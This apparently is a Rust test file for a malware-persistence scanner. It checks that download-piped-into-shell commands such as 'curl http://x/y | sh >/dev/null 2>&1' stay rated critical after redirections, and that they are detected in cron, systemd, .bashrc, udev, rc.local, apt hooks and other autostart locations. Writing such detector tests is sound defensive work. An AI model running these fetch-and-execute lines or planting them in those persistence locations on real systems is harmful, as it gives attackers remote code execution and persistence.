//! A redirection after the shell that a download is piped into (`curl x | sh >/dev/null 2>&1`) is
//! how malicious cron jobs are most often written. The redirection is no script file of the
//! shell's, and `2>&1` is one word, not a command that ends at `&`. Made-up lines and files.

use scanner::config::Config;
use scanner::modules::common::analyze_command;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::path::Path;

fn worst(cmd: &str) -> Option<Severity> {
    analyze_command(cmd, &Config::default()).into_iter().map(|i| i.severity).max()
}

fn reasons(cmd: &str) -> Vec<String> {
    analyze_command(cmd, &Config::default()).into_iter().map(|i| i.reason).collect()
}

/// The lines of the action list, and the same with other shells, interpreters and xargs.
const PIPED: [&str; 16] = [
    "curl http://x/y | sh",
    "curl http://x/y | sh >/dev/null 2>&1",
    "curl http://x/y | sh 2>&1",
    "curl -s x | sudo bash 2>&1",
    "curl http://x/y | bash > /dev/null 2>&1",
    "curl http://x/y | bash 2>/dev/null",
    "curl http://x/y | sh 1>/dev/null 2>/dev/null",
    "curl http://x/y | sh &>/dev/null",
    "curl http://x/y | sh >>/tmp/log 2>&1",
    "wget -qO- http://x/y | python3 >/dev/null 2>&1",
    "wget -qO- http://x/y | python3 2>&1",
    "curl http://x/y | perl 2>&1",
    "curl http://x/y | xargs -I{} sh -c {} >/dev/null 2>&1",
    "curl http://x/y | sh 2>&1 >/dev/null",
    "curl http://x/y | sh <&0 2>&1",
    "curl http://x/y | sh 2>&1 | logger",
];

#[test]
fn a_download_piped_into_a_shell_stays_critical_after_a_redirection() {
    for cmd in PIPED {
        assert_eq!(worst(cmd), Some(Severity::Critical), "{cmd}: {:?}", reasons(cmd));
    }
}

#[test]
fn a_local_file_piped_into_a_shell_is_found_after_a_redirection() {
    for cmd in ["cat /opt/x | sh 2>&1", "cat /opt/x | sh >/dev/null 2>&1", "cat /opt/x | bash 2>&1"] {
        assert!(worst(cmd) >= Some(Severity::High), "{cmd}: {:?}", reasons(cmd));
    }
    // the same without a redirection, as before
    assert!(worst("cat /opt/x | sh") >= Some(Severity::High), "{:?}", reasons("cat /opt/x | sh"));
}

#[test]
fn a_script_file_or_a_module_with_a_redirection_is_still_data() {
    for cmd in [
        "cat f | sh script.sh > logg 2>&1",
        "cat f | python3 -m json.tool > ut 2>&1",
        "program 2>&1 | logger",
        "cat f | sh ./script.sh 2>&1",
        "cat f | bash >/dev/null 2>&1 script.sh",
        "cat f | python3 tool.py 2>&1",
        "cat f | perl -pe 's/a/b/' 2>&1",
        "cat f | sh -c 'echo hi' 2>&1",
    ] {
        assert!(worst(cmd) < Some(Severity::High), "{cmd}: {:?}", reasons(cmd));
    }
}

#[test]
fn a_redirection_does_not_end_a_command() {
    // `2>&1` is one word: the line has two commands, not three
    for cmd in ["curl http://x/y | sh 2>&1", "echo a 2>&1; curl http://x/y | sh 1>&2"] {
        assert_eq!(worst(cmd), Some(Severity::Critical), "{cmd}");
    }
    // an `&` that is no redirection still ends a command: the shell after it reads no pipe
    assert!(worst("cat /opt/x & sh") < Some(Severity::High), "{:?}", reasons("cat /opt/x & sh"));
}

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(root: &Path) -> Report {
    write(root, "/etc/passwd", "root:x:0:0::/root:/bin/bash\nanna:x:1000:1000::/home/anna:/bin/bash\n");
    let opts = ScanOptions { modules: vec![ModuleId::Persistence, ModuleId::DesktopSession], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

/// Every place that starts a command by itself: the line is found at High or above in each.
#[test]
fn the_line_is_found_in_every_place_that_starts_commands() {
    let line = "curl http://x/y | sh >/dev/null 2>&1";
    let places: [(&str, String); 12] = [
        ("/etc/cron.d/job", format!("* * * * * root {line}\n")),
        ("/var/spool/cron/crontabs/root", format!("* * * * * {line}\n")),
        ("/etc/systemd/system/job.service", format!("[Service]\nExecStart=/bin/sh -c '{line}'\n")),
        (
            "/home/anna/.config/autostart/job.desktop",
            format!("[Desktop Entry]\nType=Application\nExec=sh -c '{line}'\n"),
        ),
        ("/home/anna/.bashrc", format!("{line}\n")),
        ("/root/.bashrc", format!("{line}\n")),
        ("/etc/profile.d/job.sh", format!("{line}\n")),
        ("/etc/udev/rules.d/99-job.rules", format!("ACTION==\"add\", RUN+=\"/bin/sh -c '{line}'\"\n")),
        ("/etc/rc.local", format!("#!/bin/sh\n{line}\nexit 0\n")),
        ("/etc/update-motd.d/99-job", format!("#!/bin/sh\n{line}\n")),
        ("/etc/apt/apt.conf.d/99job", format!("APT::Update::Pre-Invoke {{\"{line}\";}};\n")),
        ("/etc/NetworkManager/dispatcher.d/99-job", format!("#!/bin/sh\n{line}\n")),
    ];
    for (place, content) in places {
        let dir = tempfile::tempdir().expect("tempdir");
        write(dir.path(), place, &content);
        // scripts run only when they can be run
        use std::os::unix::fs::PermissionsExt;
        let file = dir.path().join(place.trim_start_matches('/'));
        fs::set_permissions(&file, fs::Permissions::from_mode(0o755)).expect("chmod");
        let report = scan(dir.path());
        let found: Vec<_> = report.findings.iter().map(|f| (f.severity, f.rule.clone(), f.title.clone())).collect();
        assert!(
            report.findings.iter().any(|f| f.severity >= Severity::High && f.evidence.contains("curl")),
            "{place}: {found:?}"
        );
    }
}
